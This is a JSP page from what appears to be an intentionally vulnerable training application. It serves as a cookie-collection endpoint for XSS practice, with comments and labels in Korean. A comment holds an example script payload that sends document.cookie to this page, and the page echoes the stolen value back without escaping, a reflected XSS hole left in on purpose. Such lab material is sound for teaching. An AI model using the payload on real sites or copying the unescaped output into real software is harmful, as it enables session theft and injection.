<%@ page language="java" contentType="text/html; charset=UTF-8" pageEncoding="UTF-8" %>
<%
/*
 * 쿠키 수집 페이지 (XSS 실습용)
 *
 * [취약점] XSS 공격 결과 수집 포인트
 * XSS 페이로드에서 document.cookie를 이 페이지로 전송하도록 유도
 * 예: <script>document.location='getCookie.jsp?c='+document.cookie</script>
 *
 * 이 파일은 교육 목적으로만 존재하며, 실제 운영 환경에 배포하지 말 것
 */

String cookie = request.getParameter("c");
%>
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<title>쿠키 수집 (XSS 실습)</title>
<link rel="stylesheet" href="css/style.css">
</head>
<body>
<div class="container">
    <h2>[실습] 탈취된 쿠키</h2>
    <p>XSS 공격으로 탈취된 쿠키 정보:</p>
    <!-- [취약점] XSS 실습용 — 수신된 쿠키값을 그대로 출력 -->
    <pre style="background:#f5f5f5;padding:10px"><%= cookie != null ? cookie : "(없음)" %></pre>
    <p style="color:red">⚠️ 이 페이지는 XSS 공격 시나리오 실습 전용입니다.</p>
</div>
</body>
</html>
